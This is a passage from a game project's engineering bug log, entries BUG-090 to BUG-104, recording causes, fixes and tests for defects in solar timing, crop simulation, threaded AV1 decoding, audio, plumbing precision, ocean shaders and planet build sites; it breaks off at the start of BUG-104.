## BUG-090: the gameplay sun and the drawn sun disagree aboard the home station (FIXED v0.1397.0, 2026-09-28)

Found by a read-only survey while preparing seasonal daylight for the garden.
The home is a station in equatorial geosynchronous orbit (`data/stations/home.ron`:
`period: Synchronous`, `inclination_deg: 0.0`, phased over Silverdale). Two
separate suns run the game:

- GAMEPLAY: `solar::sun_factor(hour)` is a fixed 6:00 to 18:00 arc on the
  global game hour. Solar panels, crop light, the grow-light timer
  (`farming::lighting::lamps_on_at`) and `farming::DAYLIGHT_FRACTION` all read it.
- DRAWN: the sky's sun is the real Keplerian ephemeris on the WALL clock
  (`src/lib.rs` ~9395, `sun_rel_earth_m`), at a permanent equinox
  (`dev_travel.rs` "eternal equinox"), lighting the hull through
  `station::to_hull`.

Aboard, the deck's local solar time is about the game hour + 3.85 h + the Sun's
real ecliptic longitude / 15 (derived, not yet measured), so on 2026-09-26 the
deck's noon falls near game hour 20, when `sun_factor` says night, and the
offset drifts through a full day each real year. A player can see the sun up
while the crops and panels are in the dark, or the reverse. Not measured in the
running game yet: confirm with a rig capture at game hours 12 and 20.

Also found: the gameplay latitude aboard is a default 45 degrees
(`body_environment::REFERENCE_LATITUDE_DEG`, used only for temperature), the
data files size the home as a GROUND site at Silverdale 47.6 N
(`data/home_outline.json`, `data/world/spawn.ron` `homestead_orbit`, parsed by
nothing), and the station is really at 0 degrees. Which of these the home is
decides whether it has seasons at all (at equatorial GEO the sun is up about
12 h all year), so the fix waits on that decision (docs/PRIORITIES.md).

**Fixed 2026-09-28**, after the operator settled the day (24 hours by default,
configurable, an hour always an hour) and put the spaceship first. The survey
was right about the effect and wrong about one cause: the drawn Sun already
turned the planet on the GAME clock (`dev_travel::planet_spin_from_time`,
since v0.878), but the planet's spin is tied to the sun's azimuth, which
creeps a full turn a year, while `station::orbit::propagate` placed the home by
the game clock alone. So the longitude below the home was `-122.3 - azimuth +
180` degrees: right in late September, a full turn out by the next. Two parts:

1. **The home hangs over its longitude on every date.** `orbit::over_its_longitude`
   adds `azimuth - 180` degrees to a synchronous orbit's phase, from the same
   `engine::frame_lock::sun_azimuth` the spin uses. The home's noon is now at
   20:09 on the game clock (longitude 0's time) all year, which is where the
   pinned home vantages already put it.
2. **The home reads its own time.** The engine publishes the home's longitude
   (`HOME_LONGITUDE_KEY`, from `orbit::hang_longitude_deg`), and the solar
   panels, the grow lights' timer and the crops' sunlight read
   `GameTime::solar_hour_at` there; the HUD aboard and the wake notice show the
   home's time, as the HUD on a planet already showed the place's.

Test `a_synchronous_station_hangs_over_its_longitude_on_every_date` checks, at
four sun azimuths, three days and seven hours, that the home is over -122.3
and that the deck (LVLH) has the sun above it exactly when the home's clock
says the sun is up; seen red by propagating without the re-phase.

Closed after the fix, same day: a panel at a planet build site uses its own
site's longitude (`solar::site_longitude_deg`, v0.1413.0),
the weather's day and night warmth follows the hour where the player is
(`weather::local_solar_hour`: the player's longitude on a world, the home's
elsewhere; test `the_day_warmth_follows_the_players_own_hour`, seen red by
reading the game clock's hour, v0.1414.0), and the F11 panel's hour
slider already reads the HUD's local hour, which the fix set aboard the home.
Still open: the latitude question (the station is at 0 degrees, the
temperature reference at 45, the data at Silverdale's 47.6) waits for ground
farming.

## BUG-091: plot areas were never published on a fresh boot, so every plot counted one plant (FIXED v0.1369.0)

v0.1364.0 added `publish_grow_plots` (the grow machines, their positions and plot areas, for the
grow lights, the per-plot plant count, soil pH buffering and pollination) and called it from
`rebuild_machine_objects` only. A fresh boot records the grow machines in
`engine::world_load` and never runs that rebuild, so until the player first edited a machine
the DataStore had no "grow_plots", "grow_instances" or "grow_plot_area_m2": every plot
harvested, fed and watered as one plant, grow lights lit nothing, and the bed Plant button fell
back to TYPE-tagged units. Every unit test inserted its own maps, so none could see it. Found by
the plot-drawing work (2026-09-26) when its first after-photo showed no change. Fix:
`world_load` publishes the plots as soon as it records the grow anchors.

## BUG-092: nine defects in the day's garden releases, found by review (FIXED v0.1373.0; the last item closed by the one clock, v0.1395.0)

An independent review of v0.1363.0 to v0.1372.1 (a read-only critic agent that
drove the shipped crate from a scratch test package) found:

1. **Every crop ripened at (n-1)/n of its growth_days,** 17% early for a
   six-stage tomato, against plants.csv ("days from planting to harvest"), the
   light model's doc and the food model. `stage_from_progress` now reaches the
   last stage at progress 1.0 and the soil uptake follows. Test
   `a_crop_ripens_at_its_growth_days_and_not_before`.
2. **Pest controls charged per crop entity,** not per plant: a 128-plant bean
   field was hosed with 2 L and sprayed with one bottle. Now per plant. Test
   `a_control_is_charged_for_every_plant_in_the_plots`.
3. **The grow-light timer lit the plots but the light drew 100 W around the
   clock;** the editor's meter assumed 14 h. `GrowLight` carries its watts and
   the tick sets the draw from the timer; the meter charges the timer's 6 h.
   Tests `a_grow_light_draws_power_only_while_its_timer_has_it_on`,
   `the_power_meter_charges_the_timer_hours`.
4. **Weeds on an emptied bed** prompted "hoe them", then the hoe was refused
   and no row showed. An empty bed can be hoed or mulched bare and is listed.
   Test `an_emptied_bed_can_be_hoed_and_is_shown`.
5. **The showcase stagger ignored the 10x growth speed,** so nearly every
   staggered crop spawned ripe. Ages now run on the growth clock.
6. **Hand-planted crops were held to a soil pH no one could change.** A crop
   with no grow unit is not pH-modelled. Test
   `a_hand_planted_crop_is_not_held_to_soil_ph`.
7. **OPEN: room air and the water tanks run on clocks 72x apart.** The
   humidity balance (and the crops' breathing) runs on game hours; the tanks
   are billed per real day (irrigation, humidifiers). Mass is not conserved.
   This is the same question as the body clock against the garden clock and
   waits on the operator's decision (docs/PRIORITIES.md). **Mass half fixed
   2026-09-26 (ship life support):** the air now condenses the water back and
   every flow crosses between the clocks as litres a day on both sides, so a
   day's water balances on each clock (`the_gardens_water_balances_across_the_two_clocks`).
   Which clock is right, and so how long a garden day lasts, was answered by
   the operator on 2026-09-27 (a 24-hour day, an hour always an hour) and
   built as ONE game clock in v0.1395.0: the room air and the crops run on
   game hours, and the irrigation and humidifier litres are billed per game
   minute (`irrigation_demand_lpm`), so both sides are on the same clock.
   CLOSED 2026-09-28.
8. **Later picks are rescaled by season health at each pick,** though the code
   comment said they were not. The behaviour is kept (a drought during the
   window lowers the picks after it) and the comment corrected.
9. **The rubber tree was felled at its only harvest** after six years. It is
   now tapped every two days for 20 years (harvest_windows.ron, Britannica).

Also: the legume, tuber and oilseed fields sowed wheat from the Plant button
(own grow media now), and the mushroom rack's Humidity slider did nothing (the
tent humidifier holds the air; the slider is gone). Each test was run red by
undoing its fix first.

## BUG-093: threaded AV1 decode aborted the lib test run; rav1d over-borrowed at the frame's left edge (FIXED v0.1374.0)

**Symptom.** `just verify` intermittently aborted the whole lib test process
(1 in 5 full runs on 2026-09-25), hiding every other result:
`thread 'rav1d-worker-6' panicked at ...\rav1d-1.1.0\src\disjoint_mut.rs:837:13:
overlapping DisjointMut: current: & _[1566..1578] ... cdef.rs:207:28, existing:
&mut _[800..1568] ... cdef_apply.rs:56:22`, then "panic in a function that
cannot unwind" and exit 0xc0000409 (STATUS_STACK_BUFFER_OVERRUN).

**Which tests.** The only non-ignored tests that decode AV1 with rav1d's
worker threads are the `engine::screens::video` tests: the screen opens its
player with `VideoPlayer::open`, which asks rav1d for its automatic thread
count (one per logical processor, 12 here), and cargo runs several of them at
once. The `media::tests` pin one thread.

**Reproduction (2026-09-27, debug test build).** `engine::screens::video`
at 12 test threads: 1 abort in 150 runs, the exact signature above. A new
ignored stress, `media::tests::rav1d_threaded_decode_stress` (six decoders at
once, automatic threads, 40 decodes each): 8 aborts in 20 runs, every one the
same two-element overlap (e.g. `& _[3102..3114]` against `&mut _[2336..3104]`).

**What was actually wrong: rav1d 1.1.0, not our use of it.** Our wrapper
(`src/media/video.rs`) drives each context from one thread, releases every
picture before returning and unrefs every packet. The overlap is inside rav1d:
`padding` in `src/cdef.rs` copies the two rows above a block from the CDEF
line buffer by borrowing columns `0..x_end`, starting two pixels left of the
block. At the frame's left edge (`HAVE_LEFT` is cleared for every block at
`bx = 0`, `cdef_apply.rs`) it reads only columns `2..x_end`, but it still
borrowed the two before, which in the line buffer are the last two elements of
the previous superblock row's region; with postfilter threading another worker
can be writing that region at the same time (`backup2lines`, cdef_apply.rs:56,
the `&mut [800..1568]` whose end is the reader's row start at 1568). The same
over-borrow was in the bottom-row copy. So no pixel was read while written (the
decode is byte-identical threaded and single-threaded), but a shared borrow of
memory another thread holds mutably is undefined behaviour in Rust, and a
release build keeps it: the checker is compiled out, not the overlap. rav1d
1.1.0 is the latest release; `main` had the same code and the issue tracker no
report of it on 2026-09-27. The 2026-09-17 note in docs/design/media-player.md
had called it "rav1d's instrumentation, not this code" and the release build
unaffected; the first half was right, the second was not.

**Why not single-threaded tests or a single-threaded product.** Tests on one
thread would hide it while the shipped build kept the overlapping borrow, and
the product cannot drop rav1d's threads: 1080p decodes at 28.4 fps on one
thread against 69 with them (docs/design/media-player.md).

**Fix.** `vendor/rav1d`: the published 1.1.0 (minus the assembly our build
never compiles) with `padding` borrowing exactly the columns it reads,
`x_start..x_end`, for the top and bottom rows; wired through
`[patch.crates-io]` in Cargo.toml. vendor/README.md records the change and how
to return to crates.io once upstream fixes it. Upstream not yet told (a report
is a public post; the operator's call).

**Verified (2026-09-27, the vendored crate in this checkout).**

| Run | Runs | Aborts | "overlapping DisjointMut" |
|---|---|---|---|
| `engine::screens::video`, 12 test threads | 150 | 0 (published crate: 1) | 0 |
| `rav1d_threaded_decode_stress` | 20 | 0 (published crate: 8) | 0 |
| the whole lib suite | 5 | 0 | 0 |

At the published crate's stress rate, twenty clean runs would happen by chance
about 4 times in 100,000. New test `threaded_decode_is_bit_identical_to_single_threaded`
(not ignored): the fixture decoded with automatic threads is byte-for-byte the
single-threaded decode, hash `bc2eee527943655c` with the published crate and
with the patched one. The two "run it in release" notes on the audio-device
tests are gone.

**Found alongside, not this bug.** In the 150 screens runs, 4 failed
normally (no abort), all in
`engine::screens::video::tests::a_looked_at_or_paused_clip_draws_and_keeps_input_while_an_unwatched_one_drops_it`;
the 150 runs on the published crate had 2 such failures. A test that assumed a
paused clip can deliver no new frame: BUG-094, fixed.

## BUG-094: a video screen test assumed a paused clip delivers no new frame (FIXED v0.1374.1)

**Symptom.** `engine::screens::video::tests::a_looked_at_or_paused_clip_draws_and_keeps_input_while_an_unwatched_one_drops_it`
failed now and then under load, with no abort: 4 in 150 runs of the screens
tests at 12 test threads (2026-09-27), then 1 in 150 on a rerun, and 2 in 60
with six copies of the tests running at once. The rerun's message:
`unwatched, nothing new: no draw`, left `Compose { px: (1280, 720), upload:
true, strip: false }`, right `Keep`. `upload: true` means a newly decoded
frame had arrived. With six copies the same test also failed one step earlier,
on `the paused draw uploaded what there was to upload`.

**What was wrong: the test, not the player.** The test pauses the clip and
then expects a tick with nothing new to draw. Pausing stops the player's
CLOCK, not its decode thread. On a loaded machine the decoder can still be
behind the position where the clock stopped, so frames at or before that
position keep arriving after the pause and are due. Handing them out is right
(a paused film should show the picture at the paused position), and this is
the draw the test saw. The earlier assertion was wrong as well:
`frame_dirty` is cleared only by the GPU upload, and the test's draw helper
has no GPU, so "false after the paused draw" held only while no frame had
arrived at all.

**Fix (test only, plus one test-only accessor).** After pausing, the test
rewinds the paused clip to its first frame (`seek_to_start`), so where it
stops no longer depends on how long the first half took. It then waits until
the decoder has got past the paused clock: the new `VideoPlayer::decoder_past_clock`
(`#[cfg(test)]`, `src/media/mod.rs`) is true once a queued frame is ahead of
the clock or the decoder has finished. From then on no frame can fall due. The
test now stands in for the upload its GPU-free draw cannot do
(`frame_dirty = false`), and asserts that the paused clip has its first
picture in hand instead.

**Verified (2026-09-27).** Screens tests at 12 test threads: 0 in 150 runs failed.
Six copies at once: the target test failed 0 in 60 (the old test: 2 in 60) runs. Still able to fail:
with the drop removed from `plan_frame`'s Keep path, the backlog assertion
reads 26 events, not 0.

**Found, left alone.** With six copies at once (72 test threads on 12 logical
processors), two real-time tests fail on their wall-clock floors:
`frames_arrive_at_the_clip_size_in_pts_order_and_loop` (36 and then 51 of 60
runs; its floor is 30 of the clip's 59 frames in 2.6 s, and at that
oversubscription the player drops frames by design) and
`notices_and_the_paused_picture_lay_out_at_the_display_size` (2 of 60; it
gives the first frame 2 s to arrive). Neither failed at the normal test run's
load: 0 in 450 screens runs and 5 whole-suite runs on 2026-09-27.

## BUG-095: every boot played a looping 440 Hz tone from the workshop screen (FIXED v0.1376.0)

**Symptom (operator, 2026-09-27).** "The screen that's playing the constant
high pitch buzz. That's very distracting every single time a fresh instance
boots up, especially when I'm watching a movie or playing some other game."

**Cause.** `wall_screen_5` in the workshop (`data/machines/home.ron`) plays
`media/demo_colour_bar.webm` on loop, and that clip's audio is a 440 Hz test
tone (`data/media/README.md`). A video screen attached its sound on the first
tick that had a player and an audio device, so the tone started on every
boot. That included every instance an agent or a rig launched in the
background, which already opened without taking focus but still made sound.

**Fix, two layers.**
- A video screen starts MUTED, the rule browsers apply to autoplaying video.
  The strip shows Unmute on a clip with a sound track. No stream is attached
  until the first Unmute; a Mute after that keeps the stream and sends
  silence. The state is not saved, so every boot is quiet
  (`engine/screens/video.rs`, `VideoProvider::sound_on`).
- An instance launched in the background by a script opens no audio device
  (`lib.rs`, the same `launch_focus::launch_in_background()` decision that
  keeps it from taking focus). The operator's own launches keep their sound.

**Found on the way.** `mix_moved`, the gate that keeps a still listener from
re-sending the mix every frame, held a Mute from a quiet mix: 0.0012 to 0.0
sat inside its 0.004 epsilon, so the silence was never sent. Going into or
out of silence now always counts.

**Verified.** New test `a_screen_starts_muted_and_unmute_turns_its_sound_on`
clicks the real Unmute button through egui; it was seen red with the screen
starting unmuted. The audio-device test now also checks that nothing attaches
before Unmute and that Mute sends silence; it runs on this machine and
passes. The 28 screen tests pass.

## BUG-096: the water tanks lost every small flow at frame rate (FIXED, ship life support, 2026-09-26)

Found by the clock-boundary balance test while building ship life support
(docs/design/ship-life-support.md). `PlumbingSystem` integrated each island's net
flow into its tanks in f32, one frame at a time. A tank's level near 8,000 L has
a float step of about 0.0005 L, and any change smaller than half of that rounds
to nothing. At 60 frames a second that is any net flow under about 0.9 L/min: a
household tap's 0.17 L/min (0.00005 L a frame) never left the cistern, and a
garden whose draw and return nearly cancel left the level frozen. The "days of
water left" the home showed drained far slower than its flows said. Fix:
`plumbing.rs` integrates in f64 and carries what rounding keeps out of the tanks
to the next tick, per island, so every litre that crosses lands; what a full or
dry tank cannot take or give is still spilled or unmet. Test
`a_trickle_reaches_a_big_tank_at_frame_rate` (an hour of 0.17 L/min at 60
frames a second takes 10.2 L), seen red by dropping the carry.

## BUG-097: seams in the v0.1377 and v0.1378 garden batch, found by review (FIXED v0.1379.0 and v0.1381.0)

A critic review of the batch (911b9fc3..b20b24d7), made because systems built
side by side disagree where they meet. It found nine; seven are fixed here.

**Fixed in v0.1381.0 (on the mushroom-CO2 branch, which owned those files).**
Loads are now fed critical first, a load drawing nothing is never shed, and
every air machine writes the draw it would take each step, so a shed one
comes back; a tent breathes only the blocks planted, at each species' rate.
The two defects as found:
1. HIGH: the power system switched the air handlers and the CO2 scrubber off
   whenever the grid was short, every night. A 0 W consumer (Station-supplied
   mode, or an idle handler) always fails `remaining >= draw && draw > 0`, and
   an unpowered unit never asks for power again. The tests never ran the power
   system. Related: `electrical.rs` feeds consumers priority-descending, so a
   "priority 1, shed last" load is shed first.
2. MEDIUM: a mushroom tent breathed for all ten blocks however many shelves
   were planted.

**Fixed here:**
3. Taking a row cover off just before harvest cancelled the whole pollination
   penalty (`harvest_set` read the cover at harvest). A field crop with a
   record now keeps it, and its flowers after the cover comes off count as
   pollinated.
4. With pests Off, a cover left on stayed invisible and unremovable but kept
   cutting the fruit set. Pollination now ignores covers with pests Off, as
   warming already did.
5. A row cover on an indoor bed said it shut the bees out, but the hive still
   pollinated it. A cover now removes hives and devices from the areas under
   it, and the flowering notice under a cover says what works there.
6. Taking a cover off recounted its pieces from the ground covered then, so
   pieces appeared or vanished on the hand-planted area. The pieces laid are
   now recorded (`AreaPests::cover_pieces`) and handed back exactly.
7. Moving a rack in the editor left its tent, plants and published plot where
   it had stood. The editor's fast path now moves grow anchors and replants
   only the moved machines.
8. Any launch not started from Explorer (Steam, a .bat, a terminal) was
   silent with no way back. The first click into such a window now opens the
   audio device; an agent's rig, never clicked into, stays silent.
9. The pest notice offered a row cover on towers and racks and greenhouse
   natural enemies on outdoor fields; it now offers only what can be used
   there. The rack's shelves sat from 1/5 to 5/5 of its height, so the top
   shelf's mushrooms pushed through the tent roof; shelves now start just
   above the floor with each shelf's spacing free above it.

Each code fix has a test seen red on a deliberate break.

## BUG-098: dry mushroom caps drew as tree bark (FIXED v0.1386.0)

Found by a read-only lighting review on 2026-09-27. The procedural plant mesh
tags each face with an organ in spare UV bits, and a face with no bit takes
the shader's bark branch. The mushroom blocks (v0.1385.0) put every dry cap
(shiitake, button) and its stem, the bare shiitake block, the bed's compost and
casing, the X-cut and the filter patch on that untagged `Stem` organ. Bark
fissure cells are tens of centimetres across, so a whole 5 cm cap landed inside
or outside one crack and single caps drew at about 0.4 of their colour, one
darker than its neighbour for no reason. Fix: a fourth organ, `Organ::Plain`
(bit 21), matte with a fine mottle at the object's own scale
(`90-fragment-main.wgsl`, the PLAIN MATTE TISSUE branch), used for all of
those; only the bed's wooden tray keeps the grained wood look. Tests
`fungus_nothing_but_the_tray_is_shaded_as_bark` (seen red with dry caps back
on `Stem`) and `plain_organ_bit_rides_alone_and_keeps_the_color`.

## BUG-099: a video test counted frames against the wall clock and failed under load (FIXED v0.1387.0)

`frames_arrive_at_the_clip_size_in_pts_order_and_loop` (src/engine/screens/video.rs)
watched the demo clip for a fixed 2.6 s and wanted 30 frames. With five agent builds
running beside `just verify` on 2026-09-27, only 15 arrived, twice in one afternoon:
`poll` drops late frames by design, and a starved decoder is late. The player was
right and the test measured the machine. It now runs until it has what it checks
(30 frames, and frames from after a wrap), with a 30 s deadline, so a quiet machine
still finishes in about 2.1 s and a loaded one simply takes longer. The defects the
count exists for (a decoder that never wakes, a stale generation) deliver a handful
and never reach 30, so they still fail, at the deadline. Same class as BUG-094.

The same afternoon `synthetic_tile_samples_through_the_global_grid`
(crates/humanity-terrain/src/terrain_tiles.rs) reported "tile never arrived". It gave its loader
thread 5 s, and it wrote its tile to a FIXED path under the system temp directory,
`hos_tile_test`, which every test process on the machine shares: with several
worktree agents running `cargo test` at once, another run could rewrite or delete
the file mid-read. Which of the two it was is not known, so both are fixed: the
deadline is 30 s, and that test and twelve others that wrote fixed temp paths
(machines.rs, persistence.rs, ship/home_structure.rs) now put the process id in
the name, so concurrent runs never share a file.

Later the same day, with the suite taking twice its usual time beside several
agent builds and a GPU session, two more failed and passed alone:
`notices_and_the_paused_picture_lay_out_at_the_display_size` (a frame within a
fixed 2 s) and `a_real_frame_survives_the_whole_pipeline_to_a_viewer` (the
publisher checked for a connection after a fixed 400 ms, and one frame sent
once after a fixed 150 ms settle, which can go out before the viewer is
registered). Both now wait for their condition up to 30 s, and the live test
offers the frame every 200 ms until the viewer has one (v0.1392.0).

## BUG-100: seams in the sleep and offline batch, found by review (FIXED v0.1387.0, before release)

A critic review of the built beds and chests work and offline progression rung 2,
merged side by side, found no high defect and four others, all fixed before either
shipped:

1. While asleep the clock runs at 120x, and crafting, mining and farming follow it
   through `time::scaled_dt`, but the power grid and the animals ran on raw frame
   time. A night slept cost the batteries and the genset 1/120 of the night while
   the crafts they powered ran all of it, so sleeping erased the night's power
   deficit, and hens laid nothing overnight. `ElectricalSystem` (fuel and battery
   charge) and the livestock yield timers now follow `scaled_dt`; movement and the
   log cooldown stay on real time. At normal speed nothing changes. Tests
   `a_fast_clock_drains_the_bank_by_game_time` (red: 1.37 Wh drawn where 166.7
   were due) and `yields_ripen_on_the_game_clock`.
2. A sleep in progress survived loading another save (ESC > Play or Characters):
   the clock stayed at 120x for the loaded character, or a character whose clock
   was ahead woke "rested" without sleeping. A clock outside the night (before it
   began, or more than 60 game seconds past its end) now ends the sleep unrested
   and puts the clock back. Test
   `a_clock_that_jumps_out_of_the_night_ends_the_sleep_unrested`.
3. The saved storage pool used an empty list to mean "this save never wrote one",
   so a home whose containers were all emptied, saved, then stashed into and
   re-applied kept the live pool beside the rewound backpack, doubling the stashed
   goods (a path character select now takes). `WorldSave.placed_items` is an
   Option: None keeps the seeded default, an empty list comes back empty. Test
   `a_pool_saved_empty_comes_back_empty`.
4. Two tests were weaker than their comments: the toggle-off test promised the
   drone stays where it was with no drone in the save, and the save round trip
   never went through JSON or carried the standing order. Both now do.

## BUG-101: parallel straight stripes across the ocean sun glint from 55 km (FIXED v0.1389.0)

Seen at fixture `deck-55-nadir`: the glint was crossed by a grating of
parallel diagonal stripes 18 px apart, one wavelength of the 850 m train (the
first report guessed 2 km). Cause: every analytic wave train
bends its crests with a domain warp, and a v0.1020 perf gate switched the
whole warp off below about 24 px per wavelength, on the assumption that the
anti-alias fade had already blurred the train away by then. It had not: the
fade (`detail_octave_fade_aa`) keeps a train visible down to 9 px, so between
9 and 36 px each train was drawn with dead-straight crests. From 55 km that is
the 850 m train (proven by a same-boot arm with that train removed: the
grating vanished); from about 105 to 280 km the 2 km train does the same.

Fix (`20-surface-detail.wgsl` `wave_octave`): the COARSE warp now runs
wherever a train is drawn; only the fine warp keeps the perf gate. Measured in
one boot with `scripts/ocean-stripe-metric.mjs` (share of the glint's detail
energy in its strongest spectral bin): 0.59 to 0.05 at 55 km, 0.21 to 0.03 at
150 km; the 700 m sea view differs from the old shader no more than the old
shader differs from itself a few minutes later; no measurable cost (under
0.1 ms of `gpu.celestial_t`). Rust mirror `renderer::water::wave_warp`, test
`a_visible_wave_train_never_draws_straight_crests`, which also evaluates the
old law and asserts it was straight.

## BUG-102: built pieces and the shelter test used the wrong frame off the ship (GATED v0.1390.0; FIXED v0.1393.0 with planet build sites)

Found by a critic review of the shelter commit (961745f7) on 2026-09-27, before
it shipped. Built pieces live in the HOME frame and are drawn at the station
offset, but placement (`engine/build_place.rs`) and the shelter test
(`engine/survival_env.rs`) used the raw camera position. Aboard, where the two
frames agree, that is right, but aboard there is no weather: outside the home
is vacuum. On a planet, where the weather is, walking moves the ship frame and
not the camera, so a piece placed from the surface was drawn at the station
hundreds of km up, and the HUD said "Sheltered" wherever the player walked in
the rain. The root is older than the shelter commit (the old build path and
the bed and chest use test took the raw camera position too), and the
commit's tests could not see it: every one runs in a flat Y-up world.

Gated in v0.1390.0: a piece in hand places only while `aboard_station` (the
flag that already gates the home's walls, floors and elevators), with a plain
hint off the ship, and the shelter test runs only aboard, so nothing claims
shelter where it cannot be true. The real fix, pieces anchored to the planet
they stand on, is its own increment, with the review's other findings: a
building bigger than one roof tile never counts as sheltered (the wall search
reaches only 0.5 m past the one roof overhead); `OnTop` pieces can land on a
lower storey; the machine and door "[E]" prompts still show while E would
build; nothing stops two pieces being built in one spot; small overlaps float
a piece; and the build pose is recomputed at the key press rather than taken
from the ghost.

**Fixed 2026-09-27: planet build sites.** A piece placed on a planet now
stands in a BUILD SITE (`systems/construction/site.rs`): the body it stands
on and an origin in that body's unrotated frame, in f64, with a flat tangent
frame (Y the local up) that follows from the origin alone. The piece's
Transform is site-local and it carries a `PlanetSite` component; a home piece
has none. A new piece joins the site of the nearest piece already standing
within 1 km of it (and that site's metre grid), and the player is at the site
of the nearest piece within 1 km. Every query that compares pieces (what a
piece rests on, the shelter, the look ray, a duplicate) runs in one frame
only. The ghost, the build pose, the shelter test, the stations and the bed
and chest look ray all convert the player into that frame from the frame
lock's anchor (the eye in the body's frame) and the camera's look
(`engine/planet_build.rs`, read from the engine in one place, `PlayerView`),
and the aim meets the drawn ground under the crosshair
(`placement::aim_point_on_ground`, sampling the same surface the walk clamp
stands the player on). Each frame a site piece is drawn at `render_off + rot *
p`, with the very `render_off` and `rot_d` the celestial loop places that
body's terrain with (one binding, handed to `note_body`), in the celestial list
only, at every distance: a hill hides it, it casts the sun's shadow, and
whatever stands in front of it stays in front. The celestial pass's near plane
is 5 cm (`renderer::camera::CELESTIAL_NEAR_M`), so a wall beside the eye is not
cut open. The save carries the site. The v0.1390.0 gate is gone; building still refuses, with a
plain hint, in open space, in a vehicle, while flying, and on water. The
review's other findings, fixed with it: roofs that touch are one covered area
(`uses::covered_run`), so an 8 x 8 m hall under four tiles shelters every
point inside; OnTop rests only on pieces standing on the player's own storey
(`placement::STOREY_STEP_M`); the machine, door, talk, vehicle and livestock
"[E]" prompts hide while E would build; a second build of the same box, or of
one still going up, is refused before anything is spent; overlaps under 5 cm
no longer lift a piece; and E builds the ghost's pose, carried on the build
request. The survival context's "inside the home" test also now requires the
home frame, since on a planet the parked camera's local position could sit
inside the home's box. Tests (each seen red by a mutation that was run): the
planet-fixed draw while the ship frame moves, the planet shelter following the
player, the site round-tripping a save, the 8 x 8 hall, the storey filter, the
duplicate, the ghost's exact pose, the site frame's f64 exactness, the ground
aim, the 5 cm overlap, the frame filter.

**The review of that fix (2026-09-27), all fixed before it shipped.** (1) HIGH:
the first version drew a second copy of every site piece within 2 m of the eye
in the scene pass, because the celestial pass's near plane was 1 m (its corner
reaches 2.27 m from the eye at 90 degrees vertical and 16:9, not the 1.8 m first
written here). The scene pass clears depth, so the copy was painted over
everything drawn only in the celestial pass: a chest inside the hut vanished
behind its own wall, and a wall's buried base painted over the grass on a
slope. The near copy is deleted; the celestial near plane went from 1 m to 5 cm,
one shared constant used by every site that builds or reads that projection
(the frame loop's culling frustum, the god rays, the SSAO, the cloud composite,
the emission pass, the tests). Reverse-Z into a float depth buffer keeps the
same relative precision whatever the near plane is (depth = near / distance),
so no range gains z-fighting (tested at every range from 0.5 m to the Sun, and
compared in the rig from orbit and at the limb); the two shaders that tested
depth against a fixed 1e-7 for "sky" now take the threshold from the projection.
(2) Overlapping sites: membership followed the nearest site ORIGIN, so a hut
900 m from its origin was ignored once a second site started 200 m from it.
Membership now follows the pieces (above). (3) Home-frame leaks now reachable
on a planet: a stove or oven built on Earth was wired onto the orbiting home's
power island, a station built on a planet counted for crafting aboard, and a
planet build took materials from the home's storage. Now a planet station is
on no grid until its own site makes power (it reads "no power: nothing at this
site makes power, and the home's grid is in orbit" on the Crafting page),
station availability follows where the player is (the home's machines and
built stations aboard, the site's built stations on a planet, none elsewhere),
and a planet build takes only what the player carries, with a hint under the
crosshair saying what is missing. (4) The dev `build` showcase verb has no dev
gate, like every other showcase verb; its doc comment now says so. (5) Tests
the review asked for: the chest in front of its wall (routing plus depth order,
and the planet-built-inside rig vantage, which stands the eye inside an open
hut with a chest and a furnace in front of the north wall), note_body handed
the terrain's own `rot_d`, the player's frame following the anchor and not the
parked camera, and "inside the home" requiring aboard. Each new test was seen
red by the mutation its comment names.

## BUG-103: rectangular blocks in the open-sea colour seen from orbit (FIXED v0.1392.0)

Seen at fixtures `deck-55-nadir` and `ocean-glint-150km`: hard, straight-edged
blocks in the regional sea colour. They were seams along the lattice lines of
`value_noise`, which `sea_var` in `ocean_shell` sums over three octaves. The
old `value_noise` hashed its corners with the FLOAT `hash21` of
`i + vec2(1.0, 0.0)` and so on. Two neighbouring cells share a corner, and the
shader compiler is free to round the two routes to it differently (for
example by folding the `+ 1.0` into hash21's first multiply for one cell). At
lattice coordinates in the thousands, which every planet-scale caller reaches
(sea colour 700 to 3,500, shore 70,000, the finest land octave 800,000), one
ulp is enough for the float hash to return a different number, so the cells
disagreed about the corner they share and the field stepped at every line.

Proven three ways. (1) On the real GPU, in a compute test that runs the
shipped WGSL (`lattice_noise::device_tests`, DXC and FXC alike): the old
`value_noise` stepped at 12,203 of 32,768 lattice-line crossings, worst step
0.98. (2) In one boot through the shader hot reload, with a debug arm that
paints `sea_var` (red) and a lattice-cell ID (green), scored by the new
`scripts/lattice-seam-metric.mjs` (mean step across a lattice line over the
mean step elsewhere; a smooth field reads under 1): 3.34 at 55 km and 1.68 at
150 km, the repeated old arm 3.36 and 1.68. (3) Integer corners feeding the
SAME float hash also read 0.83 and 0.81, so the mechanism is the corner route,
not the hash.

Fix (`10-lighting-patterns.wgsl`): `lattice_hash(vec2<i32>)`, pure integer (an
odd-constant combine and the lowbias32 finaliser, an exact 24-bit conversion),
and `value_noise` floors once, converts to `i32` and names every corner by an
integer add. Measured after: 0.83 (99th-percentile step across a line 12
levels before, 1 after) at 55 km and 0.815 (14 to 3) at 150 km; on the real
render at 150 km, scored on the same lines, luma 1.59 to 0.86 and hue 1.52 to
0.85. No measurable cost (`gpu.celestial` and `gpu.celestial_t` within the
same-boot spread at `ocean-700m`, `ocean-glint-150km` and
`sahara-noon-ground`). The CPU twin moved from `clouds` to
`renderer::lattice_noise`: 0 bit mismatches against the GPU over 24,576
probes up to 8,000,000, where the float `hash21` mismatches the GPU on 25% of
integer inputs, so no float-hash twin could ever be exact. Tests: the
shared-corner property to 8,000,000, the red check
`the_old_float_hash_fails_the_shared_corner_test`, known answers, the WGSL
text pin, statistics at every magnitude, and the repeat vector (52,932 cells).

Patterns: everything built on `value_noise` re-rolled with the same
statistics: sea colour, shore depth noise and surf, the wave-crest warp, land
detail, the gas giant band wobble and the material textures that use
`value_noise` or `fbm`. The same float corner route existed in `voronoi`,
`voronoi_edge`, `cloud_noise` (hash13) and `micro_noise` (a sin hash); those
now take integer corners converted to the identical float values, so their
patterns did not change (cloud pixels in the same boot differ from the old
shader no more than the old shader differs from itself). Look checks, old
against new in one boot: the 55 km glint stripe gate did not move (share3 0.083
against 0.078 to 0.088 on the old shader), sand and ocean from 700 m kept their
character, and a straight seam across the Bahama Bank shallows (a custom
`bahamas-bank-shore` camera, 0.6 km) is gone.

## BUG-104: flat rings on every dark gradient (8-bit banding) (FIXED v0.1398.0)

Reported 2026-09-24 while fixing the aurora: its faint glow drew as nested
